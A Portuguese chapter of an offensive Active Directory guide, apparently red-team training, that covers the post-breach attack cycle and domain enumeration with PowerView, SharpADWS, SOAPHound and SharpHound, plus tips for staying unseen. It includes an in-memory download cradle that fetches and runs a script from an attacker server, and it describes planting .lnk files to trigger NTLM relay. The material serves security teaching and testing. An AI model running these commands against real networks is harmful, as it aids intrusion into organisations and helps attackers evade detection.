# 13. O ciclo de ataque e a enumeração

## A premissa: a violação já aconteceu

O ponto de partida é o **assume breach**: presume-se que a organização já foi invadida e ainda não percebeu. Na prática, o atacante começa com **uma conta comum de domínio em uma máquina comum**, como se tivesse comprometido o computador de um funcionário.

Daí saem duas decisões de método:

- **Abusar de funcionalidade, não de falhas de software.** O alvo são recursos que funcionam como projetados e estão mal configurados. Isso não é corrigido com atualização.
- **Usar o que já existe no ambiente**, e executar em memória quando for preciso trazer algo.

## O ciclo

Um comprometimento de domínio não é uma linha reta. É a repetição de um mesmo ciclo, cada volta com mais privilégio que a anterior:

<figure><img src="../../.gitbook/assets/ad-fig-67.svg" alt="Uma volta do ciclo. Cada identidade nova recomeça da enumeração"><figcaption><p>Uma volta do ciclo. Cada identidade nova recomeça da enumeração</p></figcaption></figure>

<figure><img src="../../.gitbook/assets/ad-fig-68.svg" alt="Depois de dominar um domínio, o ciclo continua em escala maior"><figcaption><p>Depois de dominar um domínio, o ciclo continua em escala maior</p></figcaption></figure>

Duas perguntas movem o ciclo, e vale repeti-las a cada passo:

1. **O que a identidade que eu tenho agora pode fazer?** (resposta: enumeração)
2. **Que outras identidades existem onde eu acabei de chegar?** (resposta: extração de credenciais)

## O que perguntar ao diretório

A enumeração é possível porque qualquer usuário autenticado lê quase tudo. O risco é se perder na quantidade. Organize por perguntas:

| Pergunta | O que consultar | Por que importa |
|---|---|---|
| **Quem sou eu, de verdade?** | Todos os meus grupos, de forma recursiva | Direitos quase sempre vêm de grupos |
| **O que eu controlo?** | ACLs em que eu ou meus grupos aparecem | Capítulo [3](../como-o-ad-funciona/permissoes.md): é o caminho mais comum |
| **Onde eu sou administrador?** | GPOs que definem administradores locais; testes de acesso | Acesso a máquinas |
| **Que senhas eu posso ler?** | Permissões de LAPS e listas de leitura de gMSA | Capítulo [7](../como-o-ad-funciona/senhas-gerenciadas.md) |
| **Onde eu posso gravar?** | Compartilhamentos de arquivo e suas permissões | Lugares em que alguém, ou algo, abre o que você deixa |
| **Quem é privilegiado?** | Membros de grupos administrativos; quem tem direito de replicação | Define os alvos |
| **Onde os privilegiados fazem logon?** | Sessões em servidores | Onde as credenciais deles ficam |
| **Que serviços existem?** | SPNs (bancos de dados, web), a PKI, a sincronização com a nuvem | Superfícies específicas |
| **Para onde dá para ir depois?** | Trusts, membros externos, ACLs com SIDs de fora | Capítulo [9](../como-o-ad-funciona/trusts.md) |

{% code title="'Quem sou eu, de verdade?' — por que a resposta precisa ser recursiva" %}
```
ana
 └─ membro de: Vendas
      └─ membro de: Gerentes                 ← só aparece na busca recursiva
           └─ GenericAll sobre o grupo AdminsServidores

Uma consulta simples aos grupos da Ana mostra só "Vendas". O direito interessante está dois níveis acima.
```
{% endcode %}

Os comandos que respondem a cada pergunta, objeto a objeto, estão nos capítulos da Parte I: diretório e GPOs (1 e 2), permissões (3), senhas gerenciadas (7) e trusts (9). Neste capítulo o assunto é outro: **as ferramentas**, como cada uma é posta para funcionar e quanto custa a coleta que ela faz.

## Compartilhamentos de arquivo

O diretório não é a única coisa enumerável. Os **compartilhamentos** dos servidores dizem muito: scripts com senhas, instaladores, backups. E as permissões deles revelam onde um usuário comum consegue **gravar**.

Uma pasta gravável interessa por um motivo específico: se uma pessoa ou um processo automático **abre** o que está ali, um arquivo plantado vira execução ou vira uma autenticação capturável. Um atalho (`.lnk`) cujo destino aponta para a máquina do atacante faz quem o processa se autenticar nela, o que alimenta o NTLM relay (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)).

Como toda enumeração que toca muitas máquinas, é barulhenta. Deixar os Domain Controllers de fora da varredura reduz o risco.

### Na prática: inventariar compartilhamentos e suas permissões

O PowerHuntShares é um módulo PowerShell público que percorre uma lista de máquinas, enumera os compartilhamentos de cada uma, avalia as permissões e gera um relatório em HTML, com um resumo por gravidade e um grafo de quem acessa o quê. A discrição está na lista de alvos: um arquivo de texto com os servidores que interessam, um por linha, **sem os Domain Controllers**.

```powershell
Import-Module .\PowerHuntShares.psm1
Invoke-HuntSMBShares -NoPing -OutputDirectory <pasta de saída> -HostList .\servidores.txt
```

No relatório, procure pastas em que grupos amplos (`Everyone`, `BUILTIN\Users`) têm permissão de escrita.

## Dois caminhos até os mesmos dados

O diretório pode ser consultado por dois protocolos, e a escolha muda o quanto você aparece:

<figure><img src="../../.gitbook/assets/ad-fig-69.svg" alt="Os mesmos dados, por duas portas. A segunda é muito menos vigiada"><figcaption><p>Os mesmos dados, por duas portas. A segunda é muito menos vigiada</p></figcaption></figure>

Daí a preferência por duas opções: o **módulo ActiveDirectory da Microsoft** (assinado, funciona até em modo restrito de linguagem) e ferramentas que falam com o ADWS.

## As ferramentas, por tipo

| Tipo | Exemplos | Quando usar |
|---|---|---|
| **Módulo oficial de administração** | Módulo ActiveDirectory | Sempre que resolver. É o mais discreto |
| **Coletores via ADWS** | SOAPHound, SharpADWS | ACLs em massa e coleta para análise em grafo |
| **Scripts ofensivos (LDAP)** | PowerView | Funções prontas que o módulo oficial não tem |
| **Coletor de grafo** | SharpHound | Coleta completa, com custo de ruído |
| **Análise em grafo** | BloodHound | Achar caminhos em um ambiente grande |
| **Específicas** | certipy (PKI), PowerUpSQL (bancos) | Cada superfície tem a sua |

Cada tipo é posto para funcionar de um jeito. Os três primeiros vêm a seguir; os coletores de grafo ficam para depois da seção sobre o custo da coleta.

### Na prática: carregar o módulo ActiveDirectory sem instalar nada

O módulo oficial costuma chegar com as ferramentas de administração remota do Windows, mas não depende dessa instalação. O que faz o trabalho é uma única DLL, `Microsoft.ActiveDirectory.Management.dll`, que pode ser copiada de qualquer máquina que a tenha, junto com a pasta de manifesto do módulo. Importa-se a DLL e depois o manifesto. Como tudo é assinado pela Microsoft, isso funciona até em modo restrito de linguagem, e as consultas saem por ADWS.

```powershell
Import-Module .\ADModule\Microsoft.ActiveDirectory.Management.dll
Import-Module .\ADModule\ActiveDirectory\ActiveDirectory.psd1
# lista os cmdlets que ficaram disponíveis
Get-Command -Module ActiveDirectory
```

Em um Domain Controller o módulo já está presente, e nada disso é necessário.

### Na prática: carregar o PowerView

O PowerView é um script PowerShell público, com dezenas de funções de enumeração prontas (as de nome `Get-Domain…` e `Find-…`). É a escolha quando o módulo oficial não tem a função, como listar grupos locais definidos por GPO ou varrer o domínio atrás de ACLs interessantes. Carrega-se por *dot sourcing*: um ponto, um espaço e o caminho, o que traz as funções do arquivo para a sessão atual. Em um alvo, o mesmo arquivo vem por um cradle, direto para a memória.

```powershell
. .\PowerView.ps1
iex (New-Object Net.WebClient).DownloadString('http://<seu servidor>/PowerView.ps1')
```

O custo é duplo. O script é conhecido, então o AMSI pode barrá-lo na carga (o bypass está no capítulo [12](../as-defesas/operando-sob-defesa.md)). E ele consulta por **LDAP**, o mais vigiado dos dois caminhos da seção anterior. Um detalhe prático: use o PowerView e o módulo oficial em sessões separadas, porque carregados juntos alguns comandos deixam de funcionar.

### Na prática: consultar permissões em massa por ADWS com o SharpADWS

O SharpADWS é um binário .NET público que conversa só com o ADWS. O primeiro passo é sempre montar um **cache** local, que mapeia cada objeto do domínio ao seu SID. As consultas seguintes usam esse cache para traduzir em nomes os SIDs que aparecem nas ACLs, sem perguntar de novo ao DC.

```powershell
# 1. monta o cache
SharpADWS.exe Cache
# 2. ACLs de todos os usuários; a saída é longa
SharpADWS.exe Acl -user > acls_usuarios.txt
# só as contas com RID acima de 1000
SharpADWS.exe Acl -dn "CN=Users,DC=br,DC=acme,DC=local" -scope Subtree -rid 1000
```

Além de usuários, o comando `Acl` aceita grupos e GPOs, e a ferramenta cobre também certificados e delegações. Cada entrada vem com um campo de severidade, que ajuda a separar o interessante do rotineiro. Como ler uma ACL está no capítulo [3](../como-o-ad-funciona/permissoes.md).

## Pensando em grafo

O capítulo [3](../como-o-ad-funciona/permissoes.md) terminou com a ideia de que ataques são **cadeias de relações**. Em um domínio real há dezenas de milhares de objetos e milhões de relações. Ninguém acha o caminho à mão. O **BloodHound** carrega os dados coletados em um banco de grafos e calcula o caminho mais curto entre dois pontos.

<figure><img src="../../.gitbook/assets/ad-fig-70.svg" alt="O que o BloodHound armazena: objetos como nós, relações como arestas"><figcaption><p>O que o BloodHound armazena: objetos como nós, relações como arestas</p></figcaption></figure>

As três visões mais úteis de um nó:

| Visão | Responde |
|---|---|
| **Outbound Object Control** | O que este objeto controla? (as ACLs a favor dele) |
| **Inbound Object Control** | Quem controla este objeto? |
| **Affecting GPOs** (em OUs e computadores) | Que políticas se aplicam aqui? |

## O custo de cada tipo de coleta

Nem toda coleta fala só com o DC. Algumas **conectam em todas as máquinas do domínio**, o que é lento e muito visível.

| O que é coletado | Com quem a ferramenta fala | Ruído |
|---|---|---|
| Usuários, grupos, OUs, GPOs, ACLs, trusts, PKI | Só o DC (LDAP ou ADWS) | Baixo, principalmente por ADWS |
| Administradores locais definidos por GPO | Só o DC e o SYSVOL | Baixo |
| **Sessões** (quem está logado onde) | **Cada computador** | Alto |
| **Administradores locais reais** de cada máquina | **Cada computador** | Alto |
| Coleta nos **Domain Controllers** | Os DCs, diretamente | Alto: é onde estão os sensores |

A forma discreta é coletar o que vem do diretório, deixar de fora o que exige tocar cada máquina, e **excluir os DCs** da coleta de sessões.

### Na prática: coletar para o BloodHound por ADWS com o SOAPHound

O SOAPHound é um coletor público, em .NET, que gera arquivos no formato do BloodHound falando **somente** com o ADWS, como o módulo oficial. Ele é mais discreto que os coletores tradicionais por dois motivos. O tráfego vai para a porta 9389, onde quase não há detecção de rede. E, em vez de muitas consultas específicas, ele pede **todos os objetos de uma vez**, com um filtro genérico, e cruza os dados localmente. A coleta tem dois passos:

```powershell
# 1. monta o cache
SOAPHound.exe --buildcache --nolaps --cachefilename C:\coleta\br.cache
# 2. coleta no formato do BloodHound
SOAPHound.exe --domain br.acme.local --dc dc-br01.br.acme.local --bhdump --outputdirectory C:\coleta --cachefilename C:\coleta\br.cache --nolaps
```

| Passo | O que acontece |
|---|---|
| **1. Cache** (`--buildcache`) | Uma consulta traz o SID, o GUID e o nome distinto de todos os objetos. O arquivo resultante serve para resolver as referências que aparecem nas ACLs e nas listas de membros |
| **2. Coleta** (`--bhdump`) | Com o cache carregado, busca os atributos de todos os objetos e os trusts, e grava em `--outputdirectory` os arquivos que o BloodHound importa |

{% code title="O filtro genérico, visível na própria saída da ferramenta" %}
```
Gathering AD data
ADWS request with ldapbase (DC=br,DC=acme,DC=local), ldapquery: (!soaphound=*) and ldapproperties: [name, sAMAccountName, ...]
Gathering AD data complete
Output files with prefix "full" generated in C:\coleta\
```
{% endcode %}

O filtro `(!soaphound=*)` quer dizer "todo objeto que **não** tem um atributo chamado soaphound", ou seja, todos. Nada nele revela o que se procura. `--nolaps` deixa de fora os atributos de LAPS. `--domain` e `--dc` apontam o domínio e o servidor; sem eles, vale o domínio atual. As formas curtas `-c` e `-o` equivalem a `--cachefilename` e `--outputdirectory`. O que **não** vem nessa coleta é o que exige tocar cada máquina: sessões e administradores locais reais.

### Na prática: coletar com o SharpHound, escolhendo os métodos

O SharpHound é o coletor oficial do BloodHound: um binário .NET que consulta o DC por LDAP e, conforme os métodos pedidos, conecta-se a cada computador do domínio. É o que tem a coleta mais completa e o maior ruído. Os dois comandos abaixo são os dois extremos da tabela acima.

```powershell
# tudo: fala com todas as máquinas e com os DCs
SharpHound.exe --collectionmethods All
# métodos escolhidos, sem os DCs
SharpHound.exe --collectionmethods Group,GPOLocalGroup,Session,Trusts,ACL,Container,ObjectProps,SPNTargets,CertServices --excludedcs
```

A segunda forma tira os métodos mais barulhentos (`RDP`, `DCOM`, `PSRemote`, `LocalAdmin`) e, com `--excludedcs`, não coleta nos Domain Controllers, onde está o sensor de identidade. Repare que `Session` continua na lista: ainda há uma conexão a cada computador que não é DC. Para não tocar em máquina nenhuma, tire-o também, ou use o SOAPHound.

O coletor precisa ser da mesma geração do BloodHound que vai ler os dados. Há a versão antiga (*Legacy*, sobre um banco Neo4j local) e a *Community Edition* (CE), com interface web; o método `CertServices` só existe na segunda. Nas duas, o resultado da coleta é enviado pela interface. A partir daí valem as três visões descritas acima e as buscas prontas, como a de caminhos mais curtos até os Domain Admins.

{% hint style="warning" %}
**Rastro**

A enumeração é a fase em que um atacante mais se expõe sem perceber, porque nada dá erro. Um único usuário consultando dezenas de milhares de objetos em um minuto, ou abrindo conexão com todos os servidores, é um dos padrões mais fáceis de detectar.
{% endhint %}

## Enumerar além do próprio domínio

As mesmas consultas funcionam contra outros domínios e florestas com que haja trust, apontando para o servidor de lá. Dois cuidados:

- **Procure pelo SID, não pelo nome.** O nome da sua conta não é resolvido nas respostas de outra floresta.
- **Você vê como um usuário autenticado comum** daquele lado. É suficiente para ler ACLs e a maior parte dos objetos.

### Na prática: apontar as ferramentas para outro domínio

Cada ferramenta tem o seu parâmetro para isso: `-Server` no módulo oficial, `-Domain` no PowerView, `--domain` e `--dc` no SOAPHound.

```powershell
Get-ADGroupMember -Identity 'Enterprise Admins' -Server acme.local
Get-DomainGroupMember -Identity "Enterprise Admins" -Domain acme.local
# o seu SID, para usar como filtro
Get-DomainUser -Identity ana | select name,objectsid
Get-DomainObjectAcl -Domain parceiro.local -ResolveGUIDs | ?{$_.SecurityIdentifier -match '<SID da ana>'}
```

As duas últimas linhas são o primeiro cuidado posto em prática: descobre-se o próprio SID e filtram-se por ele as ACLs do outro lado. A enumeração dos trusts em si está no capítulo [9](../como-o-ad-funciona/trusts.md).

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Enumere com perguntas, não com ferramentas: quem eu sou de verdade, o que eu controlo, onde sou administrador, que senhas posso ler e para onde posso ir. Prefira as fontes que só falam com o diretório.
{% endhint %}
